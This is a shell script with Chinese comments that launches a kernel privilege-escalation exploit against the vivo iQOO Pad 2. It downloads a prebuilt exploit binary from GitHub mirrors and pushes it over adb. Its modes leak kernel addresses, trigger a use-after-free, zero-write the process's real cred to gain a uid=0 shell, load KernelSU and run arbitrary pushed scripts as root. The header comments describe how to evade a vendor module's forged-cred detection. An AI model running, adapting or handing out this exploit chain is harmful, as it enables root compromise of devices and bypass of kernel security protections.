#!/data/data/com.termux/files/usr/bin/sh
# go_root48.sh -- iPA2453 (vivo iQOO Pad 2): 上游 CVE-2026-98260 timer + 特权任务钩子
#
# v48 的核心改动：不再伪造 cred，直接改子进程的真 cred。
#   v45-v48 每次都伪造一张 cred 放进 spray 出来的 page，再把 task->cred 指过去，
#   结果子进程每次都在 syscall 退出路径上被一个 vendor 模块直接 do_exit 掉
#   （preempt_count=2 -> scheduling while atomic），连回报都发不出来。v48 连原始
#   LSM blob 都用上了还是同样死法，说明模块在查「这张 cred 是不是伪造的」。
#   伪造至少踩五个面：不是 cred_jar 对象、cred != real_cred、blob 不是
#   lsm_cred_cache 对象（vendor 部分 rsc_alloc 是假指针）、usage 是荒谬值、
#   key 指针是我们自己填的。v48 改成四笔 mode 0 零写直接改真 cred
#   （uid/gid、suid/sgid、euid/egid、fsuid/fsgid），五个面一次性消失。
#   caps 不用伪造：commoncap.c 的 handle_privileged_root() 在 euid=0 时把
#   cap_bset（adb shell 是满的）变成 permitted + effective。
#   harvest 也改了：整环 dmesg 落盘 + grep，不再被 ezm_eio 刷屏淹没。
#
# 用法:
#   bash go_root48.sh            # 准备：下载 + 校验 + 推送 + 打印 profile
#   bash go_root48.sh build      # 打印匹配的 kernel profile（先跑这个）
#   bash go_root48.sh ids        # 探测 tracefs event id
#   bash go_root48.sh leak       # 只泄漏 base/cred/task，不触发 UAF（最安全）
#   bash go_root48.sh root       # 真 cred 零写 -> uid=0 shell（验证基础链路）
#   bash go_root48.sh shell      # 交互式 uid=0 shell
#   bash go_root48.sh fake       # 改真 cred 到 uid 0 + KernelSU late-load（目标）
#   bash go_root48.sh harvest    # 用 uid=0 抓 pstore / dmesg / last_kmsg
#   bash go_root48.sh collect    # 拉回日志
#   bash go_root48.sh reboot     # 重启（清残留的唯一安全办法）
#
# 管理器包名（fake 模式用）：
#   KSU_PKG=com.rifsxd.ksunext bash go_root48.sh fake   # KernelSU-Next（默认）
#   KSU_PKG=me.weishu.kernelsu   bash go_root48.sh fake   # 原版 KernelSU
set -u

BIN=timer_vivo48
MD5=33c7b7cc2114e70f587a869a894deeb0
SHA=3ef42ad56d670549dc947cb53f2971cdd5a8ed4a
REL=https://github.com/GSvegetable/TimerRoot-vivo/releases/download/v48
RAWBASE=https://raw.githubusercontent.com/GSvegetable/TimerRoot-vivo/$SHA/ipa2453
JSD=https://cdn.jsdelivr.net/gh/GSvegetable/TimerRoot-vivo@$SHA/ipa2453
D=/data/local/tmp
KSU_PKG=${KSU_PKG:-com.rifsxd.ksunext}
HERE=$(cd "$(dirname "$0")" && pwd)

say()  { printf '\n=== %s ===\n' "$*"; }
die()  { printf '[!] %s\n' "$*"; exit 1; }

ADDR=""
save_addr() { ADDR=$(adb devices | awk '$2=="device" && $1 ~ /:/ {print $1; exit}'); }
reconnect() {
    i=0
    while [ $i -lt 60 ]; do
        [ "$(adb get-state 2>/dev/null)" = "device" ] && return 0
        [ -n "$ADDR" ] && adb connect "$ADDR" >/dev/null 2>&1
        sleep 2
        i=$((i + 1))
    done
    return 1
}
need_adb() {
    adb start-server >/dev/null 2>&1
    save_addr
    [ -n "$ADDR" ] && adb connect "$ADDR" >/dev/null 2>&1
    reconnect || die "adb 连不上：无线调试端口变了，重新配对一次"
}
fetch() {
    _out=$1; _want=$2; shift 2
    for _u in "$@"; do
        for _i in 1 2 3; do
            rm -f "$_out"
            curl -L --max-time 240 --retry 1 -o "$_out" "$_u" >/dev/null 2>&1
            if [ -f "$_out" ] && [ "$(md5sum "$_out" | cut -d' ' -f1)" = "$_want" ]; then
                printf '    下载成功: %s\n' "$_u"
                return 0
            fi
            sleep 2
        done
    done
    return 1
}

case "${1:-}" in
  build|ids|leak|root|shell|fake|harvest|collect|reboot|push)
    ;;
  *)
    ;;
esac

need_adb

if [ "${1:-}" = "reboot" ]; then
    say "重启平板（清残留的唯一安全办法）"
    adb reboot
    exit 0
fi

if [ ! -f "$HERE/$BIN" ]; then
    say "下载 $BIN"
    fetch "$HERE/$BIN" "$MD5" \
        "$REL/$BIN" "$RAWBASE/$BIN" "$JSD/$BIN" \
        || die "三个源都失败，检查网络后重试"
fi

if [ "$(md5sum "$HERE/$BIN" | cut -d' ' -f1)" != "$MD5" ]; then
    rm -f "$HERE/$BIN"
    fetch "$HERE/$BIN" "$MD5" "$REL/$BIN" "$RAWBASE/$BIN" "$JSD/$BIN" \
        || die "md5 不符且重下失败"
fi

say "推送二进制 + 管理器包名"
adb push "$HERE/$BIN" "$D/$BIN" >/dev/null 2>&1 || die "push 失败"
adb shell "chmod 755 $D/$BIN; echo -n '$KSU_PKG' > $D/ksu_pkg; rm -f $D/timer_fake.log $D/timer.log $D/pstore.txt $D/harvest.log" >/dev/null 2>&1

case "${1:-}" in
  build)
    say "kernel profile"
    adb shell "$D/$BIN build"
    ;;
  ids)
    say "tracefs event id"
    adb shell "$D/$BIN ids"
    ;;
  leak)
    say "只泄漏，不触发 UAF"
    adb shell "cd $D && $D/$BIN leak" 2>&1 | tail -40
    ;;
  root)
    say "真 cred 零写 -> uid=0"
    adb shell "cd $D && $D/$BIN" 2>&1 | tail -40
    ;;
  shell)
    say "交互式 uid=0 shell"
    adb shell "cd $D && $D/$BIN shell"
    ;;
  fake)
    say "假 cred 满 caps + KernelSU late-load（管理器: $KSU_PKG）"
    # 设备端用 setsid 脱离会话，本地 adb 客户端最多等 20 秒；超时就把客户端 kill 掉。
    # 设备端进程在自己的 session 里，客户端被 kill 不影响它继续跑。
    adb shell "cd $D && (setsid $D/$BIN fake >$D/timer_fake.log 2>&1 </dev/null &)" >/dev/null 2>&1 </dev/null &
    _ap=$!
    _i=0
    while [ $_i -lt 20 ] && kill -0 $_ap 2>/dev/null; do
        sleep 1
        _i=$((_i + 1))
    done
    kill $_ap 2>/dev/null || true
    wait $_ap 2>/dev/null || true
    sleep 25
    say "设备端日志"
    adb shell "cat $D/timer_fake.log" 2>&1 | tail -80
    ;;
  task)
    [ -n "${2:-}" ] || die "用法: bash go_root48.sh task <本地脚本路径>"
    say "推送特权任务脚本 -> $D/user_task.sh"
    adb push "$2" "$D/user_task.sh" >/dev/null 2>&1 || die "push 失败"
    adb shell "chmod 755 $D/user_task.sh" >/dev/null 2>&1
    adb shell "ls -l $D/user_task.sh"
    ;;
  harvest)
    say "用 uid=0 抓上一轮崩溃证据"
    adb shell "cd $D && $D/$BIN shell" <<'CMDS' 2>&1 | tail -120
{ echo '===== pstore ls ====='; ls -l /sys/fs/pstore/ 2>&1; } > /data/local/tmp/harvest.log 2>&1
for f in /sys/fs/pstore/*; do echo "===== $f ====="; cat "$f" 2>&1; done >> /data/local/tmp/harvest.log 2>&1
{ echo '===== last_kmsg ====='; cat /proc/last_kmsg 2>&1 | tail -60; } >> /data/local/tmp/harvest.log 2>&1
{ echo '===== dmesg ====='; dmesg 2>&1 | tail -60; } >> /data/local/tmp/harvest.log 2>&1
{ echo '===== logcat kernel ====='; logcat -b kernel -d 2>&1 | tail -60; } >> /data/local/tmp/harvest.log 2>&1
{ echo '===== bootreason ====='; getprop ro.boot.bootreason; getprop sys.boot.reason; } >> /data/local/tmp/harvest.log 2>&1
cat /data/local/tmp/harvest.log
CMDS
    adb pull "$D/harvest.log" "$HERE/harvest.log" >/dev/null 2>&1
    ;;
  collect)
    say "拉日志"
    for f in timer_fake.log timer.log harvest.log pstore.txt; do
        adb pull "$D/$f" "$HERE/$f" >/dev/null 2>&1 && echo "    拉回 $f"
    done
    adb shell "ls -l $D/ | head -30" 2>&1
    ;;
  push)
    ;;
  *)
    say "kernel profile（确认内核匹配）"
    adb shell "$D/$BIN build"
    ;;
esac
